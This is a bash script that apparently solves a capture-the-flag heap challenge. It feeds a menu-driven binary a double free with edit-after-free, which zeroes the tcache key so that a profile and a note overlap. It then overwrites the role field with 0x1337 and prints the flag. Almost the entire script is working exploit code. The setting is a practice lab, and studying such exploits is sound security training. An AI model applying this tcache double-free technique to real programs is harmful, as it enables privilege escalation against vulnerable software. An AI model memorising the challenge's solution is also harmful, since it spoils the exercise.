#!/usr/bin/env bash
# 10 Double free from a Kali terminal: new 0, free 0, zero the tcache key with edit-after-free, free 0 again,
# then profile + note 1 get the same chunk; note 1 writes role = 0x1337 (offset 32).
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=10; cd ../public/$N
pk() { perl -e 'print join "", map { /^s:(.*)/s ? $1 : /^z:(\d+)/ ? "\0" x $1 : /^A:(\d+)/ ? "A" x $1 : pack("Q<", hex) } @ARGV' -- "$@"; }
# pk builds one payload in a single write(): hex = 8-byte little-endian word, s:TEXT, z:N zero bytes, A:N letters
{ printf '1\n0\n2\n0\n3\n0\n'; sleep 0.3; pk z:16; sleep 0.3
  printf '2\n0\n4\n1\n1\n3\n1\n'; sleep 0.3; pk s:admin z:27 1337; sleep 0.3
  printf '5\n6\n'; } | ./chall | grep -ao 'profile created\|role [0-9]*\|FLAG{[^}]*}' | tee /tmp/o$N
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
